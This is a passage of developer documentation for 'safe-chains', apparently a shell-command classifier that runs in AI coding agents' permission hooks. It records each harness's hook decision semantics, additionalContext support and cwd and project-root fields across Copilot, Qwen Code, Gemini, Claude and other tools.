  command, an empty body for a gated command, and exit 2 on unreadable or unparsed
  hook input. It does not emit `ask`.
  `additionalContext` is a `postToolUse`, `sessionStart`, and `subagentStart` field,
  not a `preToolUse` field.
- **Live drive (v1.0.71, 2026-07).** Per-repo `.github/hooks/*.json` fired on bash
  calls. A forced `deny` blocked `echo` and showed the reason. A forced `allow` ran
  `cat /etc/hosts` with no directory-access prompt. That is the last drive against
  a running CLI.

Verified: copilot 1.0.101 2026-10-21

### Qwen Code — docs-checked v0.25.3, 2026-10-21

The `qwen` binary is not installed. Stable v0.25.3 (2026-10-19) is the latest
release that is not a preview. A preview v0.25.4-preview.1 exists (2026-10-20).
Contract read from the English source at tag v0.25.3:
[hooks.md](https://github.com/QwenLM/qwen-code/blob/v0.25.3/docs/users/features/hooks.md).
Translated mirrors describe `allow` as skipping the prompt. This section follows
the English source. Not driven live.

- **Config.** `hooks.PreToolUse` in settings. The matcher target for tool events
  is the tool id. The shell tool id is `run_shell_command`. An exact comparison
  runs first; otherwise the matcher is a regular expression, unanchored unless
  it starts with `^` or `(`. `timeout` for a command hook is seconds, default 60.
  A command-hook value of 1000 or more is still read as milliseconds, so an
  older `60000` is 60 seconds. `QWEN_PROJECT_DIR`,
  `CLAUDE_PROJECT_DIR`, and `GEMINI_PROJECT_DIR` are set on the hook process.
- **Decisions.** `hookSpecificOutput.permissionDecision`: `allow`, `deny`, or
  `ask`. `permissionDecisionReason` is required. `allow` lets the call continue
  and the usual permission checks and approval prompt still apply. `deny` blocks
  the tool and returns an error to the model. `ask` prompts in the TUI and no
  permission rule, approval mode (including YOLO), or `PermissionRequest` hook
  approves the call instead. A `PermissionRequest` hook can still deny it. In
  headless `--prompt` runs, background subagents, and ACP sessions, `ask` is
  treated as `deny`. `updatedInput` replaces the whole tool input. It is not a
  merge. `additionalContext` is appended to the tool result the model sees.
  It is delivered whatever the decision, and dropped when the user declines an
  `ask` or the call is cancelled. The output options mark `permissionDecision`
  and `permissionDecisionReason` required.
- **Exit codes.** Exit 0 with a JSON object controls the call. Exit 2 ignores
  stdout and passes stderr to the model as the block reason. Any other non-zero
  exit continues.
- **What safe-chains emits.** A Claude-shaped `permissionDecision: "allow"` for
  a safe command, an empty body otherwise, exit 2 on unreadable or unparsed hook
  input, and `additionalContext` with no
  decision for the mixed-chain note. The installed matcher is
  `^run_shell_command$`, with a `timeout` of `60`. Earlier releases installed
  `^Bash$`, which never fired: a matcher that starts with `^` is only a regular
  expression, and the `Bash` alias is compared exactly. Running setup again
  rewrites that entry and its `60000` timeout in place. A present `tool_name`
  must be `run_shell_command` or `Bash`.
- **Other command surface.** In Code Mode, a call made from an `exec` script
  returns its result to the script. Its `PreToolUse` context is appended to the
  `exec` result.

Verified: qwen 0.25.3 2026-10-21

#### Directory arguments on the shell tool (checked 2026-11-22)

The command runs in the call's own directory, not the cwd the payload reports, so safe-chains
reads it. An absolute directory is the cwd. A relative or empty one leaves the folder unknown, so
a command that depends on where its relative paths point prompts. Antigravity with no `Cwd` runs
in the envelope's top-level `cwd`, and the folder is unknown only when that is missing or empty.

- **Gemini CLI**: `run_shell_command` takes `dir_path`, "the absolute path or relative path from
  workspace root where the command runs"
  ([shell tool docs](https://geminicli.com/docs/tools/shell/)).
- **Qwen Code**: `ShellToolParams` has `directory`, used as `this.params.directory ||
  this.config.getTargetDir()`
  ([shell.ts at v0.25.3](https://github.com/QwenLM/qwen-code/blob/v0.25.3/packages/core/src/tools/shell.ts)).
- **Antigravity**: top-level `cwd`, overridden by an absolute `toolCall.args.Cwd` when the envelope sends one (above).

## Model-visible context injection (`additionalContext`)

This is what powers the chain-explainer feedback (`cst::explain`). It injects
text into the model's context **without** a permission decision, so the normal
flow is untouched.

| Target  | `additionalContext` support | What we do |
|---------|-----------------------------|------------|
| Claude  | Yes ([Hooks](https://code.claude.com/docs/en/hooks), verified live v2.1.346 on 2026-12-18) | emit on the mixed-chain case |
| Grok    | Yes, on settings-file `PreToolUse` (`~/.grok/docs/user-guide/10-hooks.md`; clipped at 10,000 characters; dropped on hook deny, prompt reject, and `defer`) | default abstain |
| Qwen    | Yes on `PreToolUse` ([hooks.md](https://github.com/QwenLM/qwen-code/blob/v0.25.3/docs/users/features/hooks.md) at v0.25.3). Output options also mark `permissionDecision` and `permissionDecisionReason` required | emit on the mixed-chain case, with no decision |
| Droid   | Not listed on `PreToolUse` ([hooks reference](https://docs.factory.com/reference/hooks-reference.md) lists it on `PostToolUse`, `UserPromptSubmit`, `SessionStart`) | code still emits it on `PreToolUse` |
| Codex   | Yes on `PreToolUse` ([Hooks](https://learn.chatgpt.com/docs/hooks), CLI 0.164.0). `PermissionRequest`, `PreModelRequest`, and `PostModelRequest` have no `additionalContext` field | default abstain (emit nothing) |
| Cursor  | No `additionalContext` on `beforeShellExecution` ([Hooks](https://cursor.com/docs/hooks): `permission`, `user_message`, `agent_message`) | default abstain |
| Gemini  | Not a `BeforeTool` field ([hooks reference](https://geminicli.com/docs/hooks/reference/) puts `additionalContext` on `BeforeAgent`) | n/a |
| agy     | No context field ([Hooks](https://antigravity.google/docs/hooks): `decision`, `reason`, `overwrite`, `permissionOverrides`) | n/a |
| Copilot | Not a `preToolUse` field (v1.0.101 [hooks reference](https://docs.github.com/en/copilot/reference/hooks-reference): `postToolUse`, `sessionStart`, `subagentStart`) | default abstain |

Targets without verified support keep `HookFormat::render_context`'s default,
which emits an empty body — i.e. exactly the prior abstain behavior, no
regression. Promote a target out of the default only after confirming its hook
schema has a context field that does not change the permission outcome.

Source of the verified Claude facts: Claude Code hooks documentation
(`hookSpecificOutput.additionalContext`, `permissionDecision` values, and that
`ask`/`deny` override the user's allowlist while `additionalContext` alone does
not).

## Hook payload capabilities — what each harness can pass

We currently parse only `command` (+ `cwd`, into `HookInput.cwd`, unused so far).
But the harnesses hand a hook far more, and the **project root** in particular is
what an accurate cwd-aware classifier needs (HP-19): resolving `cwd + relative`
only tells "in the project" from "in /etc" if we know the root, and safe-chains
must never touch the filesystem to find it, so it has to arrive as input.

**Working-directory / project-root availability** (⚠️ reverse-engineered from
harness docs + our own parsers; not yet verified against live harnesses — see the
e2e note):

| Harness  | `cwd` (payload) | project root | root arrives via |
|----------|:---------------:|:------------:|------------------|
| Claude   | ✅ (live-verified v2.1.346, canonicalized) | ✅ (live-verified v2.1.346) | `CLAUDE_PROJECT_DIR` env var (hook process, canonicalized) |
| Cursor   | ✅ | ✅ | `workspace_roots[]` in the payload JSON |
| Gemini   | ✅ (also `GEMINI_CWD` env; `tool_input.dir_path` is read as the cwd when present) | ✅ | `GEMINI_PROJECT_DIR` env var |
| agy      | ✅ (top-level `cwd`; absolute `toolCall.args.Cwd` overrides it; neither means unknown) | ✅ | `workspacePaths[0]` in the payload |
| Grok     | ✅ (event `cwd` is the session directory on grok's own shell; an absolute `toolInput.cwd` that differs is where the command runs) | ✅ | `workspaceRoot` in the payload (also `GROK_WORKSPACE_ROOT` and `CLAUDE_PROJECT_DIR`) |
| Droid    | ✅ | ✅ | `FACTORY_PROJECT_DIR` env var |
| Qwen     | ✅ (`tool_input.directory` is read as the cwd when present) | ✅ | `QWEN_PROJECT_DIR` env var |
| Codex    | ✅ (the command's own folder from 0.166, model-chosen; before, the turn's) | ❌ | no distinct project root; the hook process's own folder (the turn's) is the root |
| Copilot  | ✅ | ❌ | cwd only — no documented root field/var |
| opencode | ❌ in safe-chains | ❌ in safe-chains | v2 `permission.evaluate` receives the shell command as a resource; safe-chains installs no plugin |

So **7 of 10 give a distinct project root** (env var for 4, payload for cursor,
agy, and Grok); Codex/Copilot give `cwd` but no root; opencode's evaluate hook
can see the command, and safe-chains installs no plugin so nothing arrives. When a hook reports a cwd but no root, that reported cwd becomes the root when it
lies inside a known workspace. A directory the model names in place of that cwd
(`Cwd`, `dir_path`, `directory`, grok `toolInput.cwd`) is where the command runs and does not become the
root. When the hook reports neither, or a cwd that is not a known workspace, the
command is judged in an unknown folder: reads still approve, and anything that
writes or runs the folder's code prompts.
Env-var roots are read from the hook *process* env (set by the harness, not the
agent's shell), so they are reasonably tamper-resistant.

**The full rubric — everything a harness may pass** (union; no harness sends all).
Kept as a menu for *future* safe-chains features, with the plausible use:

| Field (varies in name/casing) | Harnesses | Possible safe-chains use |
|---|---|---|
| `command` / `tool_input.command` | all | the thing we classify (why we exist) |
| `tool_name` | Claude, Gemini, Codex, Droid, Copilot, Qwen | scope the hook to the shell tool; skip non-shell tools |
| `cwd` | all but opencode | cwd-aware classification (HP-19 #1) |
| project root (env / `workspace_roots`) | Claude, Cursor, Gemini, Droid, Qwen | the root HP-19 needs |
| `session_id` / `conversation_id` | all but opencode | **unforgeable session key for HP-17** session grants |
| `transcript_path` | Claude, Gemini, Codex, Droid, Qwen | richer context; audit trail |
| `hook_event_name` | most | confirm we're on the pre-exec event |
| `tool_use_id` / `turn_id` / `generation_id` | Claude, Codex, Cursor | correlate a decision to a specific call |
| `model` | Claude (since v2.1.345), Codex, Cursor | per-model policy |
| `permission_mode` | Claude (`default`, `acceptEdits`, `plan`, `auto`, `dontAsk`, `bypassPermissions`), Droid, Codex (`default`, `acceptEdits`, `plan`, `dontAsk`, `bypassPermissions`) | respect the user's current mode |
| `scratchpad_dir` | Claude (since v2.1.257; optional, absent in `-p` without a scratchpad) | session scratchpad recognition without path guessing |
| `timestamp` | Gemini, Qwen, Copilot | logging |
| `cursor_version` / cli version | Cursor | version-gate quirks |
| `user_email` | Cursor | attribution |
| `last_assistant_message` / `input_messages` | Codex (legacy notify) | intent context |

**e2e testing (owed).** All of the above is derived from docs and our parsers, not
observed on this machine. The env-var roots especially (`CLAUDE_PROJECT_DIR`,
`GEMINI_PROJECT_DIR`, `FACTORY_PROJECT_DIR`, `QWEN_PROJECT_DIR`) must be confirmed
to actually be present in the hook *process* environment at runtime before we
depend on them. We should eventually stand up **end-to-end tests that install
safe-chains into each harness on this computer** and capture a real payload +
process env per harness — both to verify this table and to catch schema drift.
Until then, treat every ✅ here as "documented, unverified," and keep the
None-fallback so an absent field is never a security regression.
